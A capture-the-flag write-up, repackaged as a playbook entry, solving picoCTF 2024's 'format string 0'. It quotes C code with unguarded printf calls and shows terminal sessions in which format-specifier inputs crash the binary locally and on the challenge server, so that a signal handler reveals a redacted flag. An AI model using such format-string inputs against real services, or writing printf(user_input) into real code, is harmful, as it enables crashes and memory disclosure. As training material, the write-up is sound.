# format string 0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-50BE6CE79CCFB2D6`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2024/Binary_Exploitation/format_string_0.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/Binary_Exploitation/format_string_0.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** picoCTF
**Difficulty:** easy

## Description

Challenge link: https://learn.cylabacademy.org/library/433

## Concept

Challenge link: https://learn.cylabacademy.org/library/433

## Objective

Reproduce the documented solution for format string 0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse the C file
- Analyse the C file (command 2)
- Run the binary locally

## Tools

netcat, strings, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/433

**Expected:** Level: Easy
Points: 50
Tags: picoCTF 2024, Binary Exploitation, format_string, browser_webshell_solvable
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: CHENG ZHANG

Description:
Can you use your knowledge of format strings to make the customers happy?

Download the binary here.
Download the source here.

Connect with the challenge instance here:
nc mimas.picoctf.net 58598
 
Hints:
1. This is an introduction of format string vulnerabilities. Look up "format specifiers" 
   if you have never seen them before.
2. Just try out the different options

### analysis: Analyse the C file

We start by analysing the rather long C source code. First the main function. Main basically does the following: Make sure there is a flag.txt file available, Sets up a signal handler for SIGSEGV (Invalid memory references) Sets permissions (user and group IDs) with setresgid Calls the serve_patrick function If an invalid memory reference happens the sigsegv_handler function is called and will display the flag for us. Let's skip the rest of the source code for now and try out the binary.

```c
int main(int argc, char **argv){
    FILE *f = fopen("flag.txt", "r");
    if (f == NULL) {
        printf("%s %s", "Please create 'flag.txt' in this directory with your",
                        "own debugging flag.\n");
        exit(0);
    }

    fgets(flag, FLAGSIZE, f);
    signal(SIGSEGV, sigsegv_handler);

    gid_t gid = getegid();
    setresgid(gid, gid, gid);

    serve_patrick();
  
    return 0;
}
```

### analysis: Analyse the C file (command 2)

We start by analysing the rather long C source code. First the main function. Main basically does the following: Make sure there is a flag.txt file available, Sets up a signal handler for SIGSEGV (Invalid memory references) Sets permissions (user and group IDs) with setresgid Calls the serve_patrick function If an invalid memory reference happens the sigsegv_handler function is called and will display the flag for us. Let's skip the rest of the source code for now and try out the binary.

```c
void sigsegv_handler(int sig) {
    printf("\n%s\n", flag);
    fflush(stdout);
    exit(1);
}
```

### analysis: Run the binary locally

Next, we run the binary Of the choices I chose Gr%114d_Cheese and Cla%sic_Che%s%steak because the both contains format specifiers which will cause the program to remove additional items on the stack and cause an invalid memory reference. The vulnerabilities are in the printf calls without one or more format specifiers, i.e. The line int count = printf(choice1); in the serve_patrick function and The line printf(choice2); in the serve_bob function

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_0]
└─$ ./format-string-0
Please create 'flag.txt' in this directory with your own debugging flag.

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_0]
└─$ echo "<REDACTED_FLAG>" > flag.txt

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_0]
└─$ ./format-string-0
Welcome to our newly-opened burger place Pico 'n Patty! Can you help the picky customers find their favorite burger?
Here comes the first customer Patrick who wants a giant bite.
Please choose from the following burgers: Breakf@st_Burger, Gr%114d_Cheese, Bac0n_D3luxe
Enter your recommendation: Gr%114d_Cheese
Gr                                                                                                           4202954_Cheese
Good job! Patrick is happy! Now can you serve the second customer?
Sponge Bob wants something outrageous that would break the shop (better be served quick before the shop owner kicks you out!)
Please choose from the following burgers: Pe%to_Portobello, $outhwest_Burger, Cla%sic_Che%s%steak
Enter your recommendation: Cla%sic_Che%s%steak

<REDACTED_FLAG>

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_0]
└─$
```

### flag_recovery: Get the flag

Finally, we connect to the site vith netcat and gives the same answers to get the real flag For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_0]
└─$ nc mimas.picoctf.net 58598
Welcome to our newly-opened burger place Pico 'n Patty! Can you help the picky customers find their favorite burger?
Here comes the first customer Patrick who wants a giant bite.
Please choose from the following burgers: Breakf@st_Burger, Gr%114d_Cheese, Bac0n_D3luxe
Enter your recommendation: Gr%114d_Cheese
Gr                                                                                                           4202954_Cheese
Good job! Patrick is happy! Now can you serve the second customer?
Sponge Bob wants something outrageous that would break the shop (better be served quick before the shop owner kicks you out!)
Please choose from the following burgers: Pe%to_Portobello, $outhwest_Burger, Cla%sic_Che%s%steak
Enter your recommendation: Cla%sic_Che%s%steak
ClaCla%sic_Che%s%steakic_Che(null)
<REDACTED_FLAG>

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_0]
└─$
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2024/Binary_Exploitation/format_string_0.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/Binary_Exploitation/format_string_0.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
